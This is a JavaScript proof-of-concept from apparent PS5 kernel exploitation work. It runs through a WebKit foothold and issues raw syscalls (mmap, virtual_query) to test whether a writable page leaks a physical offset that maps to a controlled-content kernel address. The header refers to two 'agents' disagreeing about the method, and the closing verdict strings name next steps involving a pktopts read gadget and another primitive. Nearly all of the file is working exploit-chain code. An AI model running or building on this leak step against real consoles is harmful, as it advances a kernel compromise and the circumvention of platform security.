// LINCHPIN leak-side test (resolves a convergence DIVERGENCE): does virtual_query (0x23c) on a
// CPU-WRITABLE page disclose its backing DMEM/physical offset? One agent says flexible memory is
// direct-memory-backed (offset == absolute phys => DMAP_base+offset = controlled-content kernel VA
// = the linchpin); the other says anon/flexible is object-relative (dead). Console decides.
//
// Query a fresh mmap(anon) page (WebKit anon ~ flexible memory on PS5) and the stage backing.
// Prior EINVAL was likely flags=0; retry flags=1 (handler forces flags&=1 when [proc+0xc81] clear,
// so bit0 selects the basic "entry containing addr" query). Real handler 0x80ce2730, struct 0x48,
// memset-clean. Compare offset vs known DMEM physOffset class (~0x20xxxxxxxx) to tell phys from
// object-relative. DMAP_base this boot = 0xffffd89d00000000. Read-only. Lint: ./lint.sh.

const SYS_VQUERY = 0x23c;
const SYS_MMAP = 0x1dd;
const SYS_SOCKET = 0x61;
const SYS_BIND = 0x68;
const SYS_SENDTO = 0x85;
const SYS_RECVFROM = 0x1d;
// MAP_PRIVATE(0x2), MAP_ANONYMOUS(0x1000), AF_INET(2), SOCK_DGRAM(2) are core.js globals.
const DMAP_BASE = 0xffffd89d00000000n;
const PORT = 0x3039;
const QSZ = 0x48;
const PGLEN = 0x4000n;
const PROT_RW = 0x3;
const VQ_FLAGS = 1;

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }
function errname(n) {
  const m = { '0': 'OK', '1': 'EPERM', '2': 'ENOENT', '14': 'EFAULT', '22': 'EINVAL', '38': 'ENOTSUP' };
  return m['' + n] || `errno=${n}`;
}

let st = null;

function poc_run() {
  const backing = native_context.stage.backing;
  const info1 = malloc(QSZ + 0x10); for (let i = 0; i < QSZ + 0x10; i += 8) write64(info1 + i, 0n);
  const info2 = malloc(QSZ + 0x10); for (let i = 0; i < QSZ + 0x10; i += 8) write64(info2 + i, 0n);

  const sa = malloc(16);
  for (let i = 0; i < 16; i++) write8(sa + i, 0);
  write8(sa + 0, 16); write8(sa + 1, AF_INET);
  write8(sa + 2, (PORT >> 8) & 0xff); write8(sa + 3, PORT & 0xff);
  write8(sa + 4, 0x7f); write8(sa + 7, 0x01);
  const scratch = malloc(8); write32(scratch, 0x5a5a5a5a);

  const csock = poc_syscall(SYS_SOCKET, [AF_INET, SOCK_DGRAM, 0]); csock.socket = true;
  const cbind = poc_syscall(SYS_BIND, [0, sa, 16]); cbind.fd = true;
  const mm = poc_syscall(SYS_MMAP, [0, PGLEN, PROT_RW, MAP_PRIVATE | MAP_ANONYMOUS, 0xffffffffffffffffn, 0]);
  const vq1 = poc_syscall(SYS_VQUERY, [0, VQ_FLAGS, info1, QSZ]);
  const errcall = { address: native_context.targets.errno_fn, args: [] };
  const csend = poc_syscall(SYS_SENDTO, [0, 0, 4, 0, sa, 16]); csend.fd = true;
  const crecv = poc_syscall(SYS_RECVFROM, [0, scratch, 4, 0, 0, 0]); crecv.fd = true;
  const vq2 = poc_syscall(SYS_VQUERY, [BigInt(backing), VQ_FLAGS, info2, QSZ]);
  mm.forward = [{ to: vq1, arg: 0 }];        // mmap VA -> vquery1 arg0
  errcall.forward = [{ to: csend, arg: 1 }]; // &errno(vquery1) -> carrier

  // slots: 0 getpid,1 csock,2 cbind,3 mmap,4 vq1,5 errno_ptr,6 csend,7 crecv,8 vq2
  st = { csock: 1, cbind: 2, mm: 3, vq1: 4, crecv: 7, vq2: 8,
    info1_off: info1 - backing, info2_off: info2 - backing, scratch_off: scratch - backing, backing: backing };
  return [csock, cbind, mm, vq1, errcall, csend, crecv, vq2];
}

function res32(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }
function res64(i) { return stage_view.getBigUint64(RESULT_OFF + i * 8, true); }

function show(tag, off) {
  const q = (o) => stage_view.getBigUint64(off + o, true);
  const u = (o) => stage_view.getUint32(off + o, true) >>> 0;
  const start = q(0x00), end = q(0x08), offset = q(0x10), pm = u(0x18), bits = u(0x20);
  const phys_like = offset >= 0x1000000000n; // DMEM physOffsets were ~0x20xxxxxxxx
  beacon('VQ2', `${tag} start=0x${start.toString(16)} end=0x${end.toString(16)} offset=0x${offset.toString(16)} prot/mtype=0x${pm.toString(16)} bits=0x${bits.toString(16)} ${phys_like ? '[PHYS-LIKE -> kVA=0x' + (DMAP_BASE + offset).toString(16) + ']' : '[object-relative]'}`);
  return { offset, bits, phys_like };
}

function poc_main() {
  if (!st) { beacon('VQ2', 'state missing'); flush_beacons(); return; }
  const cpuva = res64(st.mm), r1 = res32(st.vq1), r2 = res32(st.vq2);
  const carrier_ok = res32(st.csock) >= 0 && res32(st.cbind) === 0 && res32(st.crecv) === 4;
  const errno_val = stage_view.getUint32(st.scratch_off, true) >>> 0;
  const mmFailed = cpuva > 0xffffffffffff0000n;

  beacon('VQ2', `mmap=0x${cpuva.toString(16)} vq_anon=${r1} vq_stage=${r2} vq_anon_errno=${carrier_ok ? errno_val + '(' + errname(errno_val) + ')' : '?'}`);
  flush_beacons();
  if (mmFailed) { beacon('VQ2', `VERDICT anon mmap failed (0x${cpuva.toString(16)}); can't test.`); flush_beacons(); return; }

  let anon = null, stage = null;
  if (r1 === 0) anon = show('ANON', st.info1_off);
  if (r2 === 0) stage = show('STAGE', st.info2_off);
  flush_beacons();

  let v;
  if (r1 !== 0 && r2 !== 0) v = `virtual_query still fails (anon errno ${carrier_ok ? errname(errno_val) : '?'}) with flags=${VQ_FLAGS} — try other flags, or 0x23c isn't virtual_query on 14.00.`;
  else if ((anon && anon.phys_like) || (stage && stage.phys_like)) v = `LINCHPIN LEAK-SIDE SOLVED: a CPU-writable page's offset is PHYS-like => controlled-content kernel VA = DMAP_base+offset. VERIFY: write marker to the page, confirm bytes at that kVA via the pktopts read gadget once armed, OR aim F7 here.`;
  else v = `virtual_query works but offset is OBJECT-RELATIVE for writable pages (confirms the 'dead for anon' branch). Flexible-memory disclosure does not hold; linchpin stays open — pursue the pktopts-read arming instead.`;
  beacon('VQ2', `VERDICT ${v}`);
  flush_beacons();
}
